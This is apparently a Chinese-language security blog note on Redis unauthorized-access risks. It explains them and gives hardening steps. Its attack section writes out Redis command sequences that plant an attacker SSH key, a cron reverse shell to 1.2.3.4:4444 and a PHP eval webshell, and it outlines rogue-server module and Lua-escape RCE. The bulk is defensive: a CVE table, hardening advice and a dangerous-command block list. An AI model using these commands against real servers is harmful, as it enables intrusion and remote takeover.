---
id: 1354
title: Redis 未授权访问与加固
date: 2026-10-29
tags: [检测运营, Redis, 2026]
status: published
author: K4
cover: null
---

> Redis 默认**无密码认证**且监听 `0.0.0.0:6379`，一旦暴露在公网或不可信网络，攻击者无需凭据即可执行任意命令。这是近年矿机木马（如 Muhstik、Redigo、HeadCrab）和勒索软件最常被利用的入口之一。本笔记聚焦"未授权访问"的利用链、相关 CVE，以及生产环境加固要点。

## 一、为什么 Redis 默认配置危险

- **无认证**：`requirepass` 默认空，任何能连上 6379 端口的客户端可执行全部命令。
- **绑定所有接口**：默认 `bind 0.0.0.0`（部分版本为 `127.0.0.1`，但容器/云场景常被改开）。
- **保护模式（protected-mode）**：自 3.2.0 起，默认配置且未设密码时只接受回环地址；但管理员常主动关闭它或显式 `bind 0.0.0.0`，从而失效。
- **高权限持久化**：`CONFIG SET dir/dbfilename` + `SAVE/BGSAVE` 可把内存数据或攻击者写入的内容落盘到任意可写路径（SSH、cron、Web 目录），这是大多数 RCE 利用的核心机制。
- **Docker 陷阱**：容器端口映射（`-p 6379:6379`）会绕过宿主机防火墙，把 Redis 直接暴露到公网。

## 二、常见利用链（攻击视角）

Redis 自身的未授权访问是"特性"而非单一 CVE，以下手法均不依赖漏洞补丁，纯靠配置缺陷：

### 1. 信息侦察
```bash
redis-cli -h <target> INFO          # 版本、运行用户、数据目录、内存
redis-cli -h <target> CONFIG GET dir # 当前持久化目录
```

### 2. 写入 SSH 公钥（免密登录）
前提：Redis 以 root 运行且 `/root/.ssh` 可写。
```bash
redis-cli -h <target>
CONFIG SET dir /root/.ssh/
CONFIG SET dbfilename "authorized_keys"
SET payload "\n\nssh-rsa AAAA...attacker-key... attacker@evil\n\n"
SAVE
```

### 3. 写入计划任务反弹 Shell
```bash
CONFIG SET dir /var/spool/cron/crontabs/   # 或 /etc/cron.d/
CONFIG SET dbfilename root
SET cron "\n* * * * * bash -c 'exec bash -i &>/dev/tcp/1.2.3.4/4444 <&1' \n"
SAVE
```

### 4. 写入 Webshell（需 Web 目录可写且被解析）
```bash
CONFIG SET dir /var/www/html/
CONFIG SET dbfilename shell.php
SET x "<?php @eval($_POST['c']);?>"
BGSAVE
```

### 5. 主从复制 + 恶意模块 RCE（redis-rogue-server / Exploit-DB 48272）
攻击者搭建恶意主节点，用 `SLAVEOF/REPLICAOF` 把受害 Redis 设为从，通过复制流推送恶意 `.so` 模块，再 `MODULE LOAD` 加载执行系统命令。该手法不依赖文件落盘，可绕过部分文件监控。主要影响 Redis 4.x/5.x 的模块加载功能（新版默认禁用 `MODULE` 加载需配置）。

### 6. Lua 沙箱逃逸（CVE-2022-0543，Debian/Ubuntu 打包特有）
特定发行版打包缺陷导致 Lua 沙箱失效，攻击者可用 `EVAL` 直接执行系统命令。Redigo 后门即通过互联网暴露的 6379 利用此漏洞投毒。

### 7. SSRF → Redis
Web 应用存在 SSRF 时，可把请求打向内网 `127.0.0.1:6379`，复用上述写文件手法（gopher 协议配合效果最佳）。

## 三、相关历史 CVE（需认证后触发，但仍应打补丁）

| CVE | 类型 | 影响版本（节选） | 修复版本 | 说明 |
|---|---|---|---|---|
| CVE-2022-0543 | Lua 沙箱逃逸 RCE | Debian/Ubuntu 打包的 Redis | 各发行版补丁 | 无需密码，暴露即高危；Redigo 利用 |
| CVE-2024-31449 | Lua bit 库栈溢出 RCE（需认证） | ≤ 7.4.0 | 6.2.16 / 7.2.6 / 7.4.1 | 官方 CVSS 7.0（High） |
| CVE-2024-31228 | 无界模式匹配 DoS | 多版本 | 6.2.x / 7.2.x / 7.4.x | 长匹配模式递归导致崩溃，CVSS 5.5 |
| CVE-2024-31227 | 畸形 ACL 选择器 DoS | 多版本 | 同上 | 需足够权限，CVSS 4.4 |
| CVE-2024-46981 | Lua GC 操纵 RCE（需认证） | 开启 Lua 的全版本 | 6.2.x / 7.2.x / 7.4.x | 临时缓解：ACL 禁用 `EVAL`/`EVALSHA` |
| CVE-2024-51741 | 畸形 ACL 选择器 DoS | 7.0.0+ | 7.2.7 / 7.4.2 | 同 CVE-2024-31227 一类 |
| CVE-2025-49844 | 需认证后的提权类风险 | 见官方公告 | 见官方公告 | 要求攻击者先获得认证访问 |

> 注：CVSS 数值各来源略有差异，以上以官方 Redis 公告为准；重点是"暴露 + 无认证"的组合风险远高于单个 CVE。

## 四、加固与防御（蓝队视角）

纵深防御，按性价比排序：

1. **网络隔离（最有效）**：绝不把 6379 暴露公网。用安全组/防火墙仅放通应用服务器 IP；同机部署优先用 Unix Socket 并禁用 TCP（`port 0` + `unixsocket`）。在云环境校验安全组白名单精确到 CIDR。
2. **绑定内网/回环**：`bind 127.0.0.1 ::1`（或应用服务器内网 IP）；保持 `protected-mode yes`。
3. **强制认证**：
   - 经典方式：`requirepass <足够长的随机串>`（Redis 极快，短密码可被高速爆破）。
   - Redis 6+ 推荐 **ACL**：创建具名用户，按最小权限分配命令/键空间，并禁用默认 `default` 用户的命令权限。
4. **重命名/禁用危险命令**（关闭写盘与模块 RCE 路径）：
   ```conf
   rename-command CONFIG ""
   rename-command MODULE ""
   rename-command SLAVEOF ""
   rename-command REPLICAOF ""
   rename-command FLUSHALL ""
   rename-command FLUSHDB ""
   # rename-command DEBUG ""   # 按需
   # rename-command EVAL ""     # 不用 Lua 时禁用
   ```
5. **以专用低权限用户运行**（`user redis`），数据目录权限 `700` 仅 Redis 用户可读写；确保 Redis 用户对 `/root/.ssh`、cron spool、Web 根目录**无写权限**，即使被控也无法写关键文件。
6. **启用 TLS**（Redis 6+）：`tls-port` + 证书，避免 `AUTH` 口令与命令被嗅探。
7. **升级到已修复版本**：保持 Redis 当前稳定版，定期跟进安全公告。
8. **监控与审计**：将日志送远程 SIEM；用 `ACL LOG` 观察拒绝记录；对异常 `CONFIG/SLVEOF/MODULE` 与大量 `KEYS`/`SCAN` 操作告警。
9. **容器注意**：避免 `-p 6379:6379` 直接映射，改用仅内网可达的网络或 `bind` + 网络策略。

### 加固配置示例（节选）
```conf
bind 127.0.0.1 ::1
protected-mode yes
port 6379
# 或仅用 socket：port 0 ; unixsocket /run/redis/redis.sock
requirepass "<48位以上随机串>"
# Redis 6+：
# user app on >passwd ~* &* +@all -CONFIG -MODULE -FLUSHALL
dir /var/lib/redis
rename-command CONFIG ""
rename-command MODULE ""
rename-command SLAVEOF ""
rename-command REPLICAOF ""
```

## 参考来源

- Redis 官方安全页：<https://redis.io/docs/latest/operate/oss_and_stack/management/security>
- Redis 安装与安全建议：<https://redis.io/docs/staging/release-rs-gilboa/operate/oss_and_stack/install/archive/install-redis>
- Redis 官方博客《5 Basic Steps to Secure Redis Deployments》：<https://redis.io/blog/5-basic-steps-to-secure-redis-deployments>
- PentestPad《Port 6379 – Redis》（利用手法与 CVE 汇总）：<https://www.pentestpad.com/port-exploit/port-6379-redis>
- Tiko《How a Crypto Miner Taught Us to Disable Redis CONFIG》（实战复盘）：<https://tiko.pro/?p=27>
- 绿盟威胁情报《Redis 服务器曝 2 个严重的 RCE 漏洞》：<https://ti.nsfocus.com/security-news/79vRwG>
- Redis 安全公告 CVE-2024-31449/31227/31228：<https://redis.com/blog/security-advisory-cve-2024-31449-cve-2024-31227-cve-2024-31228/>
- Redis 安全公告 CVE-2025-49844：<https://redis.io/blog/security-advisory-cve-2025-49844/>


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
